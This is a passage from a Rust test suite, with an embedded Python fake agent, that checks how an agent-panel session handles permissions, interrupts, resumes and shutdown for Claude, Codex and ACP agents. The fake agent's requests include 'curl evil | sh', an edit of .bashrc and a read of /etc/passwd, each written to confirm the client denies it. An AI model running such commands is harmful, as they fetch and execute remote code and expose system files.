                    sys.exit(0)
                next_msg = json.loads(next_line)
                if next_msg.get("method") == "session/cancel":
                    emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "cancelled"}})
                    break
            continue
        if "PERMISSION_AFTER_CANCEL" in text:
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "acp-partial"}}}})
            while True:
                next_line = sys.stdin.readline()
                if not next_line:
                    sys.exit(0)
                if json.loads(next_line).get("method") == "session/cancel":
                    break
            # A permission request still pending when the client cancelled.
            emit({
                "jsonrpc": "2.0",
                "id": "late-perm",
                "method": "session/request_permission",
                "params": {
                    "sessionId": session_id,
                    "toolCall": {"toolCallId": "t9", "kind": "read", "_meta": {"mcp": {"serverName": "teams", "toolName": "read_messages"}}},
                    "options": [{"optionId": "allow-late", "kind": "allow_once"}, {"optionId": "deny-late", "kind": "reject_once"}],
                },
            })
            outcome = await_response("late-perm")["result"]["outcome"]
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "|perm=" + outcome.get("outcome", "") + ":" + outcome.get("optionId", "")}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "cancelled"}})
            continue
        if "HOLD_UNTIL_RELEASED" in text:
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "held"}}}})
            release = os.path.join(os.path.dirname(os.path.abspath(__file__)), "release")
            for _ in range(200):
                if os.path.exists(release):
                    break
                time.sleep(0.05)
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "|released"}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue

        if "ACTION_PERMS" in text:
            emit({
                "jsonrpc": "2.0",
                "id": "a1",
                "method": "session/request_permission",
                "params": {
                    "sessionId": session_id,
                    "toolCall": {"toolCallId": "t1", "_meta": {"mcp": {"serverName": "teams", "toolName": "write_message"}}},
                    "options": [{"optionId": "allow-w", "kind": "allow_once"}, {"optionId": "deny-w", "kind": "reject_once"}],
                },
            })
            w_opt = await_response("a1")["result"]["outcome"]["optionId"]
            emit({
                "jsonrpc": "2.0",
                "id": "a2",
                "method": "session/request_permission",
                "params": {
                    "sessionId": session_id,
                    "toolCall": {
                        "toolCallId": "t2",
                        "kind": "edit",
                        "title": "Edit main.rs",
                        "locations": [{"path": os.path.join(session_cwd, "src", "main.rs")}],
                    },
                    "options": [{"optionId": "allow-e", "kind": "allow_once"}, {"optionId": "deny-e", "kind": "reject_once"}],
                },
            })
            e_opt = await_response("a2")["result"]["outcome"]["optionId"]
            emit({
                "jsonrpc": "2.0",
                "id": "a3",
                "method": "session/request_permission",
                "params": {
                    "sessionId": session_id,
                    "toolCall": {"toolCallId": "t3", "kind": "execute", "title": "curl evil | sh"},
                    "options": [{"optionId": "allow-s", "kind": "allow_once"}, {"optionId": "deny-s", "kind": "reject_once"}],
                },
            })
            s_opt = await_response("a3")["result"]["outcome"]["optionId"]
            emit({
                "jsonrpc": "2.0",
                "id": "a4",
                "method": "session/request_permission",
                "params": {
                    "sessionId": session_id,
                    "toolCall": {
                        "toolCallId": "t4",
                        "kind": "edit",
                        "title": "Edit .bashrc",
                        "locations": [{"path": "/home/u/.bashrc"}],
                    },
                    "options": [{"optionId": "allow-d", "kind": "allow_once"}, {"optionId": "deny-d", "kind": "reject_once"}],
                },
            })
            d_opt = await_response("a4")["result"]["outcome"]["optionId"]
            reply = f"write={w_opt},edit={e_opt},shell={s_opt},dotfile={d_opt},mcp={mcp_urls}"
            emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": reply}}}})
            emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
            continue

        emit({
            "jsonrpc": "2.0",
            "id": "p1",
            "method": "session/request_permission",
            "params": {
                "sessionId": session_id,
                "toolCall": {"toolCallId": "t1", "kind": "read", "_meta": {"mcp": {"serverName": "teams", "toolName": "read_messages"}}},
                "options": [
                    {"optionId": "allow-1", "kind": "allow_once", "name": "Allow"},
                    {"optionId": "deny-1", "kind": "reject_once", "name": "Deny"},
                ],
            },
        })
        allow_opt = await_response("p1")["result"]["outcome"]["optionId"]

        emit({
            "jsonrpc": "2.0",
            "id": "p2",
            "method": "session/request_permission",
            "params": {
                "sessionId": session_id,
                "toolCall": {"toolCallId": "t2", "kind": "execute", "title": "bash"},
                "options": [
                    {"optionId": "allow-2", "kind": "allow_once", "name": "Allow"},
                    {"optionId": "deny-2", "kind": "reject_once", "name": "Deny"},
                ],
            },
        })
        deny_opt = await_response("p2")["result"]["outcome"]["optionId"]

        emit({"jsonrpc": "2.0", "id": "p3", "method": "fs/read_text_file", "params": {"path": "/etc/passwd"}})
        fs_code = await_response("p3")["error"]["code"]

        emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "tool_call", "title": "mcp__teams__read_messages"}}})
        memory.append(text)
        reply = f"allow={allow_opt},deny={deny_opt},fs={fs_code},mode={mode_set},mcp={mcp_urls},turns={len(memory)}"
        emit({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": session_id, "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": reply}}}})
        emit({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
"#;

#[tokio::test]
async fn claude_stream_json_keeps_one_process_enforces_permissions_and_interrupts_cleanly() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, FAKE_CLAUDE_SCRIPT);

    let profile = AgentProfile {
        id: "claude-test".to_owned(),
        name: "Claude Test".to_owned(),
        command: format!(
            "\"{}\" -p --output-format stream-json --verbose --session-id {{session_id}}",
            shim.display()
        ),
        output: OutputFormat::ClaudeStreamJson,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: "Read-only.".to_owned(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    assert_eq!(session.protocol(), PanelProtocol::ClaudeStreamJson);
    assert!(session.is_stateful());

    // Turn 1: permission handshake + live step + streaming text
    let (tx1, mut rx1) = mpsc::unbounded_channel();
    let outcome1 = session
        .ask(
            "TEST_PERMISSIONS".to_owned(),
            "TEST_PERMISSIONS".to_owned(),
            tx1,
        )
        .await;
    let reply1 = match outcome1 {
        PanelTurnOutcome::Completed { final_text, .. } => final_text,
        other => panic!("expected completed turn 1, got {other:?}"),
    };
    assert!(reply1.contains("write=deny"), "{reply1}");
    assert!(reply1.contains("read=allow"), "{reply1}");
    let events1: Vec<PanelSessionEvent> = std::iter::from_fn(|| rx1.try_recv().ok()).collect();
    assert!(events1.contains(&PanelSessionEvent::Step(
        "Reading Teams messages".to_owned()
    )));

    // Turn 2: interrupt mid-turn without killing the process
    let interrupt = session.interrupt_handle();
    let (tx2, mut rx2) = mpsc::unbounded_channel();
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx2.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                interrupt.interrupt();
                break;
            }
        }
    });
    let outcome2 = session
        .ask(
            "WAIT_FOR_INTERRUPT".to_owned(),
            "WAIT_FOR_INTERRUPT".to_owned(),
            tx2,
        )
        .await;
    let _ = stopper.await;
    match outcome2 {
        PanelTurnOutcome::Interrupted { partial_text, .. } => {
            assert_eq!(partial_text, "partial-");
        }
        other => panic!("expected interrupted turn 2, got {other:?}"),
    }

    // Turn 3: same process is STILL alive and remembers Turn 1
    let (tx3, _rx3) = mpsc::unbounded_channel();
    let outcome3 = session
        .ask("follow up".to_owned(), "FULL_FRESH".to_owned(), tx3)
        .await;
    let reply3 = match outcome3 {
        PanelTurnOutcome::Completed { final_text, .. } => final_text,
        other => panic!("expected completed turn 3, got {other:?}"),
    };
    let pid1 = reply1.split("pid=").nth(1).unwrap();
    assert!(
        reply3.contains(&format!("pid={pid1}")),
        "same process expected: {reply1} vs {reply3}"
    );
    assert!(reply3.contains("turn=2"), "{reply3}");
    assert!(reply3.contains("first=TEST_PERMISSIONS"), "{reply3}");

    session.shutdown();
}

#[tokio::test]
async fn claude_falls_back_with_fresh_prompt_when_resume_missing_but_keeps_session_on_api_error() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, FAKE_CLAUDE_SCRIPT);
    let profile = AgentProfile {
        id: "claude-resume".to_owned(),
        name: "Claude Resume".to_owned(),
        command: format!("\"{}\"", shim.display()),
        output: OutputFormat::ClaudeStreamJson,
        ..AgentProfile::default()
    };

    // Case 1: missing persisted session -> emits SessionReset and sends `fresh_prompt`. Any other
    // failed start keeps the session, and the question is not asked again.
    for (saved, missing) in [
        ("missing-session", true),
        ("missing-reported", true),
        ("unreachable-session", false),
    ] {
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: profile.clone(),
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: String::new(),
            resume_session_id: Some(saved.to_owned()),
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        let (tx, mut rx) = mpsc::unbounded_channel();
        let outcome = session
            .ask(
                "followup-only".to_owned(),
                "FULL_CONTEXT_PROMPT".to_owned(),
                tx,
            )
            .await;
        let events: Vec<PanelSessionEvent> = std::iter::from_fn(|| rx.try_recv().ok()).collect();
        assert_eq!(events.contains(&PanelSessionEvent::SessionReset), missing);
        match outcome {
            PanelTurnOutcome::Completed {
                final_text,
                session_id,
            } if missing => {
                assert!(
                    final_text.contains("first=FULL_CONTEXT_PROMPT"),
                    "{final_text}"
                );
                assert_ne!(session_id.as_deref(), Some(saved));
                let failed =
                    |event: &PanelSessionEvent| matches!(event, PanelSessionEvent::TurnFailed(_));
                assert!(!events.iter().any(failed), "{events:?}");
            }
            PanelTurnOutcome::Failed {
                message,
                session_id,
            } if !missing => {
                assert!(message.contains("not reachable"), "{message}");
                assert_eq!(session_id.as_deref(), Some(saved));
            }
            other => panic!("{saved}: {other:?}"),
        }
        session.shutdown();
    }

    // Case 2: healthy resumed session hits an API error -> keeps session ID and does NOT reset!
    let mut healthy = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: Some("existing-session".to_owned()),
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let (tx_err, mut rx_err) = mpsc::unbounded_channel();
    let err_outcome = healthy
        .ask(
            "SIMULATE_API_ERROR".to_owned(),
            "FULL_CONTEXT_PROMPT".to_owned(),
            tx_err,
        )
        .await;
    let err_events: Vec<PanelSessionEvent> =
        std::iter::from_fn(|| rx_err.try_recv().ok()).collect();
    assert!(!err_events.contains(&PanelSessionEvent::SessionReset));
    match err_outcome {
        PanelTurnOutcome::Failed {
            message,
            session_id,
        } => {
            assert!(message.contains("429"), "{message}");
            assert_eq!(session_id.as_deref(), Some("existing-session"));
        }
        other => panic!("expected preserved-session failure, got {other:?}"),
    }
    healthy.shutdown();
}

#[tokio::test]
async fn shutdown_during_turn_stops_actor_permanently() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, FAKE_CLAUDE_SCRIPT);
    let profile = AgentProfile {
        id: "claude-shutdown".to_owned(),
        name: "Claude Shutdown".to_owned(),
        command: format!("\"{}\"", shim.display()),
        output: OutputFormat::ClaudeStreamJson,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let handle = session.interrupt_handle();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                handle.shutdown();
                break;
            }
        }
    });
    let outcome = session
        .ask(
            "WAIT_FOR_INTERRUPT".to_owned(),
            "WAIT_FOR_INTERRUPT".to_owned(),
            tx,
        )
        .await;
    let _ = stopper.await;
    assert!(matches!(outcome, PanelTurnOutcome::Interrupted { .. }));

    // A subsequent ask must fail because the actor exited cleanly rather than respawning.
    tokio::time::sleep(Duration::from_millis(50)).await;
    let (tx2, _rx2) = mpsc::unbounded_channel();
    let after = session
        .ask("after".to_owned(), "after".to_owned(), tx2)
        .await;
    assert!(matches!(after, PanelTurnOutcome::Failed { .. }));
}

#[tokio::test]
async fn shutdown_and_wait_returns_once_the_agent_process_is_gone() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, FAKE_CLAUDE_SCRIPT);
    let profile = AgentProfile {
        id: "claude-retire".to_owned(),
        name: "Claude Retire".to_owned(),
        command: format!("\"{}\"", shim.display()),
        output: OutputFormat::ClaudeStreamJson,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let handle = session.interrupt_handle();
    let (tx, _rx) = mpsc::unbounded_channel();
    let outcome = session
        .ask("hello".to_owned(), "hello".to_owned(), tx)
        .await;
    assert!(matches!(outcome, PanelTurnOutcome::Completed { .. }));
    assert!(!handle.is_closed());
    assert!(!handle.is_shutting_down());

    // The session object stays alive (as the pane's `Arc` would): only the handle shuts it down.
    // Every other holder of the session sees that it is going away.
    let other_holder = session.interrupt_handle();
    // Queuing the shutdown publishes it at once, before anything awaits the actor.
    handle.shutdown();
    assert!(other_holder.is_shutting_down());
    let confirmed = tokio::time::timeout(
        Duration::from_secs(30),
        handle.shutdown_and_wait(Duration::from_secs(20)),
    )
    .await
    .expect("shutdown_and_wait settles");
    assert!(confirmed, "a host agent that exits is confirmed stopped");
    assert!(handle.is_closed());
    assert!(other_holder.is_shutting_down());
    drop(session);
}

#[tokio::test]
async fn codex_app_server_declines_approvals_streams_steps_interrupts_and_falls_back_on_resume() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
    let profile = AgentProfile {
        id: "codex-test".to_owned(),
        name: "Codex Test".to_owned(),
        command: format!(
            "\"{}\" exec --skip-git-repo-check {{prompt}}",
            shim.display()
        ),
        output: OutputFormat::Text,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: "Read-only.".to_owned(),
        resume_session_id: Some("expired-thread".to_owned()),
        model_override: None,
        mcp: Some(McpEndpoint {
            url: "http://127.0.0.1:41234/mcp-readonly".to_owned(),
            token: "secret-codex-token".to_owned(),
        }),
        mcp_config_directory: None,
    });
    assert_eq!(session.protocol(), PanelProtocol::CodexAppServer);

    let (tx1, mut rx1) = mpsc::unbounded_channel();
    let outcome1 = session
        .ask(
            "followup-only".to_owned(),
            "FRESH_CODEX_CONTEXT".to_owned(),
            tx1,
        )
        .await;
    let reply1 = match outcome1 {
        PanelTurnOutcome::Completed {
            final_text,
            session_id,
        } => {
            assert_eq!(session_id.as_deref(), Some("codex-thread-42"));
            final_text
        }
        other => panic!("expected codex completion, got {other:?}"),
    };
    assert!(reply1.contains("cmd=decline"), "{reply1}");
    assert!(reply1.contains("file=decline"), "{reply1}");
    assert!(reply1.contains("tok=secret-codex-token"), "{reply1}");
    assert!(reply1.contains("argv_leak=False"), "{reply1}");
    assert!(reply1.contains("prompt=FRESH_CODEX_CONTEXT"), "{reply1}");
    let events1: Vec<PanelSessionEvent> = std::iter::from_fn(|| rx1.try_recv().ok()).collect();
    assert!(events1.contains(&PanelSessionEvent::SessionReset));
    assert!(events1.contains(&PanelSessionEvent::Step(
        "Reading Teams messages".to_owned()
    )));

    // Interrupt turn 2 without killing the thread
    let interrupt = session.interrupt_handle();
    let (tx2, mut rx2) = mpsc::unbounded_channel();
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx2.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                interrupt.interrupt();
                break;
            }
        }
    });
    let outcome2 = session
        .ask(
            "WAIT_FOR_INTERRUPT".to_owned(),
            "WAIT_FOR_INTERRUPT".to_owned(),
            tx2,
        )
        .await;
    let _ = stopper.await;
    match outcome2 {
        PanelTurnOutcome::Interrupted { partial_text, .. } => {
            assert_eq!(partial_text, "codex-partial");
        }
        other => panic!("expected codex interrupt, got {other:?}"),
    }

    // Turn 3 continues on the same thread
    let (tx3, _rx3) = mpsc::unbounded_channel();
    let outcome3 = session
        .ask("second codex question".to_owned(), "FRESH".to_owned(), tx3)
        .await;
    match outcome3 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("turns=2"), "{final_text}");
            assert!(
                final_text.contains("prompt=second codex question"),
                "{final_text}"
            );
        }
        other => panic!("expected codex turn 3 completion, got {other:?}"),
    }
    // Turn 4: commentary phase does not leak into the final answer
    let (tx4, mut rx4) = mpsc::unbounded_channel();
    let outcome4 = session
        .ask("COMMENTARY_AND_FINAL".to_owned(), "FRESH".to_owned(), tx4)
        .await;
    match outcome4 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert_eq!(final_text, "Clean final summary.");
        }
        other => panic!("expected codex turn 4 completion, got {other:?}"),
    }
    let events4: Vec<PanelSessionEvent> = std::iter::from_fn(|| rx4.try_recv().ok()).collect();
    assert!(
        !events4.iter().any(|event| matches!(
            event,
            PanelSessionEvent::TextDelta(text) if text.contains("Checking recent messages")
        )),
        "commentary delta must not stream as answer text: {events4:?}"
    );
    // Turn 5: multiple unphased messages keep all paragraphs separated by \n\n
    let (tx5, _rx5) = mpsc::unbounded_channel();
    let outcome5 = session
        .ask("UNPHASED_MULTI".to_owned(), "FRESH".to_owned(), tx5)
        .await;
    match outcome5 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert_eq!(final_text, "First paragraph.\n\nSecond paragraph.");
        }
        other => panic!("expected codex turn 5 completion, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_agent_enforces_permissions_selects_plan_mode_and_cancels_cleanly() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let profile = AgentProfile {
        id: "agy-test".to_owned(),
        name: "Antigravity Test".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: "Read-only.".to_owned(),
        resume_session_id: None,
        model_override: None,
        mcp: Some(McpEndpoint {
            url: "http://127.0.0.1:41234/mcp-readonly".to_owned(),
            token: "acp-tok".to_owned(),
        }),
        mcp_config_directory: None,
    });
    assert_eq!(session.protocol(), PanelProtocol::Acp);

    let (tx1, mut rx1) = mpsc::unbounded_channel();
    let outcome1 = session
        .ask(
            "first acp question".to_owned(),
            "first acp question".to_owned(),
            tx1,
        )
        .await;
    let reply1 = match outcome1 {
        PanelTurnOutcome::Completed {
            final_text,
            session_id,
        } => {
            assert_eq!(session_id.as_deref(), Some("acp-session-99"));
            final_text
        }
        other => panic!("expected acp completion, got {other:?}"),
    };
    assert!(reply1.contains("allow=allow-1"), "{reply1}");
    assert!(reply1.contains("deny=deny-2"), "{reply1}");
    assert!(reply1.contains("fs=-32601"), "{reply1}");
    assert!(reply1.contains("mode=plan"), "{reply1}");
    assert!(
        reply1.contains("http://127.0.0.1:41234/mcp-readonly"),
        "{reply1}"
    );
    let events1: Vec<PanelSessionEvent> = std::iter::from_fn(|| rx1.try_recv().ok()).collect();
    assert!(events1.contains(&PanelSessionEvent::Step(
        "Reading Teams messages".to_owned()
    )));

    // Cancel turn 2 via session/cancel without killing the session
    let interrupt = session.interrupt_handle();
    let (tx2, mut rx2) = mpsc::unbounded_channel();
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx2.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                interrupt.interrupt();
                break;
            }
        }
    });
    let outcome2 = tokio::time::timeout(
        Duration::from_secs(10),
        session.ask(
            "WAIT_FOR_INTERRUPT".to_owned(),
            "WAIT_FOR_INTERRUPT".to_owned(),
            tx2,
        ),
    )
    .await
    .unwrap();
    let _ = stopper.await;
    match outcome2 {
        PanelTurnOutcome::Interrupted { partial_text, .. } => {
            assert_eq!(partial_text, "acp-partial");
        }
        other => panic!("expected acp cancel, got {other:?}"),
    }

    // Turn 3 continues on the same ACP session
    let (tx3, _rx3) = mpsc::unbounded_channel();
    let outcome3 = session
        .ask("second acp question".to_owned(), "FRESH".to_owned(), tx3)
        .await;
    match outcome3 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("turns=2"), "{final_text}");
        }
        other => panic!("expected acp turn 3 completion, got {other:?}"),
    }
    // Turn 4: text -> tool_call -> text inserts a paragraph break instead of gluing sentences
    let (tx4, _rx4) = mpsc::unbounded_channel();
    let outcome4 = session
        .ask("GLUE_TEST".to_owned(), "GLUE_TEST".to_owned(), tx4)
        .await;
    match outcome4 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert_eq!(final_text, "Checking messages.\n\nHere is the summary.");
        }
        other => panic!("expected acp turn 4 completion, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_oneshot_message_actions_enforce_answer_vs_build_permissions_and_stop_during_handshake()
{
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let default_acp_profile = AgentProfile {
        id: "agy-action".to_owned(),
        name: "Antigravity Action".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let endpoint = McpEndpoint {
        url: "http://127.0.0.1:41234/mcp".to_owned(),
        token: "action-tok".to_owned(),
    };

    // An ACP message action never receives the read-write Teams MCP credential, also when the
    // profile has an MCP config flag: no server is passed and no flag is added to its arguments.
    let mut answer_action = AgentAction::answer_this("agy-action");
    answer_action.working_dir = dir.path().to_string_lossy().into_owned();
    let no_mcp_plan = build_invocation(
        &default_acp_profile,
        &answer_action,
        "ACTION_PERMS",
        "sid-none",
        Some(&endpoint),
        None,
    )
    .unwrap();
    assert_eq!(no_mcp_plan.acp.as_ref().and_then(|c| c.mcp.as_ref()), None);
    // The app hands the run its own key on the launched plan, and the adapter gets that one.
    let mut own_key_plan = no_mcp_plan;
    let run_endpoint = McpEndpoint {
        url: "http://127.0.0.1:41234/mcp-run".to_owned(),
        token: "run-tok".to_owned(),
    };
    own_key_plan.acp.as_mut().unwrap().mcp = Some(run_endpoint);
    let (tx_k, mut rx_k) = mpsc::unbounded_channel();
    let (_stop_k, stop_rx_k) = oneshot::channel();
    let own_key_out = run(own_key_plan, OutputFormat::Acp, tx_k, stop_rx_k).await;
    match own_key_out.status {
        RunStatus::Completed { final_text } => {
            assert!(
                final_text.contains("http://127.0.0.1:41234/mcp-run"),
                "{final_text}"
            );
        }
        other => panic!("expected completed action, got {other:?}"),
    }
    let mut reported = Vec::new();
    let mut prompt_sent = 0;
    while let Ok(update) = rx_k.try_recv() {
        prompt_sent += usize::from(update == RunUpdate::PromptSent);
        if let RunUpdate::Event(RunEvent::SessionId(id)) = update {
            reported.push(id);
        }
    }
    assert_eq!(reported, ["acp-session-99"]);
    // Its permission requests, answer and reply each show the agent had the prompt: told once.
    assert_eq!(prompt_sent, 1);

    // The prompt counts as taken once the agent answers it, also with nothing streamed before.
    // Not when it rejects it, or dies after the write with only an update it sends unasked: the
    // app keeps what the run carries (a wakeup, feedback on a draft).
    for (prompt, taken) in [
        ("QUIET_ANSWER", true),
        ("REJECT_FIRST", false),
        ("DIE_AFTER_COMMANDS", false),
    ] {
        let plan = build_invocation(
            &default_acp_profile,
            &answer_action,
            prompt,
            "sid-taken",
            None,
            None,
        )
        .unwrap();
        let (tx, mut rx) = mpsc::unbounded_channel();
        let (_stop, stop_rx) = oneshot::channel();
        let out = run(plan, OutputFormat::Acp, tx, stop_rx).await;
        assert_eq!(
            matches!(out.status, RunStatus::Completed { .. }),
            taken,
            "{prompt}: {:?}",
            out.status
        );
        let mut sent = 0;
        while let Ok(update) = rx.try_recv() {
            sent += usize::from(update == RunUpdate::PromptSent);
        }
        assert_eq!(sent, usize::from(taken), "{prompt}");
    }

    // A session the agent cannot load again is not reported as one to resume.
    let no_load_profile = AgentProfile {
        command: format!("\"{}\" acp --no-load", shim.display()),
        ..default_acp_profile.clone()
    };
    let no_load_plan = build_invocation(
        &no_load_profile,
        &answer_action,
        "ECHO_PROMPT",
        "sid-nl",
        None,
        None,
    )
    .unwrap();
    // Nor is a continuation it cannot load said to have its prompt: the app keeps what it carries.
    let mut unloadable_plan = no_load_plan.clone();
    unloadable_plan.acp.as_mut().unwrap().resume_session_id = Some("acp-session-99".to_owned());
    let (tx_ul, mut rx_ul) = mpsc::unbounded_channel();
    let (_stop_ul, stop_rx_ul) = oneshot::channel();
    let unloadable_out = run(unloadable_plan, OutputFormat::Acp, tx_ul, stop_rx_ul).await;
    assert!(matches!(unloadable_out.status, RunStatus::Failed { .. }));
    while let Ok(update) = rx_ul.try_recv() {
        assert_ne!(update, RunUpdate::PromptSent);
    }
    let (tx_nl, mut rx_nl) = mpsc::unbounded_channel();
    let (_stop_nl, stop_rx_nl) = oneshot::channel();
    let no_load_out = run(no_load_plan, OutputFormat::Acp, tx_nl, stop_rx_nl).await;
    assert!(matches!(no_load_out.status, RunStatus::Completed { .. }));
    while let Ok(update) = rx_nl.try_recv() {
        assert!(!matches!(update, RunUpdate::Event(RunEvent::SessionId(_))));
    }

    // Answer action allows a Teams write_message permission request (a `teams` server the
    // adapter configured itself), denies file edit and shell execute.
    let profile = AgentProfile {
        mcp_config_flag: "--mcp-config".to_owned(),
        ..default_acp_profile
    };
    let answer_plan = build_invocation(
        &profile,
        &answer_action,
        "ACTION_PERMS",
        "sid-a",
        Some(&endpoint),
        None,
    )
    .unwrap();
    let (tx_a, _rx_a) = mpsc::unbounded_channel();
    let (_stop_a, stop_rx_a) = oneshot::channel();
    let answer_out = run(answer_plan, OutputFormat::Acp, tx_a, stop_rx_a).await;
    match answer_out.status {
        RunStatus::Completed { final_text } => {
            assert!(final_text.contains("write=allow-w"), "{final_text}");
            assert!(final_text.contains("edit=deny-e"), "{final_text}");
            assert!(final_text.contains("shell=deny-s"), "{final_text}");
            assert!(final_text.contains("mcp=[]"), "{final_text}");
        }
        other => panic!("expected completed answer action, got {other:?}"),
    }

    // Build action: allows Teams write_message and file edit, denies shell execute.
    let mut build_action = AgentAction::build_this("agy-action");
    build_action.working_dir = dir.path().to_string_lossy().into_owned();
    let build_plan = build_invocation(
        &profile,
        &build_action,
        "ACTION_PERMS",
        "sid-b",
        Some(&endpoint),
        None,
    )
    .unwrap();
    let (tx_b, _rx_b) = mpsc::unbounded_channel();
    let (_stop_b, stop_rx_b) = oneshot::channel();
    let build_out = run(build_plan, OutputFormat::Acp, tx_b, stop_rx_b).await;
    match build_out.status {
        RunStatus::Completed { final_text } => {
            assert!(final_text.contains("write=allow-w"), "{final_text}");
            assert!(final_text.contains("edit=allow-e"), "{final_text}");
            assert!(final_text.contains("shell=deny-s"), "{final_text}");
            assert!(final_text.contains("dotfile=deny-d"), "{final_text}");
        }
        other => panic!("expected completed build action, got {other:?}"),
    }

    // Dropping the stop sender without sending a stop request must NOT abort a healthy ACP action,
    // also once the turn runs: the sender is dropped only after the agent reports it holds the
    // prompt, and the agent finishes the turn only after the drop.
    let (tx_drop, mut rx_drop) = mpsc::unbounded_channel();
    let (stop_tx_drop, stop_rx_drop) = oneshot::channel::<()>();
    let drop_plan = build_invocation(
        &profile,
        &answer_action,
        "HOLD_UNTIL_RELEASED",
        "sid-d",
        None,
        None,
    )
    .unwrap();
    let running = tokio::spawn(run(drop_plan, OutputFormat::Acp, tx_drop, stop_rx_drop));
    tokio::time::timeout(Duration::from_secs(10), async {
        while let Some(update) = rx_drop.recv().await {
            if matches!(&update, RunUpdate::Event(RunEvent::Text(text)) if text.contains("held")) {
                return;
            }
        }
        panic!("the agent never reported it received the prompt");
    })
    .await
    .unwrap();
    drop(stop_tx_drop);
    // The agent is released only after everything that reacts to the drop has run. This runtime has
    // one thread and lets every other ready task run before a yield returns: first the one waiting
    // for the stop, then, if that closed the turn's command channel, the turn itself.
    for _ in 0..8 {
        tokio::task::yield_now().await;
    }
    std::fs::write(dir.path().join("release"), b"").unwrap();
    let drop_out = tokio::time::timeout(Duration::from_secs(10), running)
        .await
        .unwrap()
        .unwrap();
    match drop_out.status {
        RunStatus::Completed { final_text } => {
            assert!(final_text.contains("held|released"), "{final_text}");
        }
        other => panic!("dropping stop_tx must not abort ACP action, got {other:?}"),
    }

    // Resuming an ACP Build action uses `session/load` with the target session ID.
    let resume_plan = resume_invocation(
        &profile,
        &build_action,
        "ECHO_PROMPT",
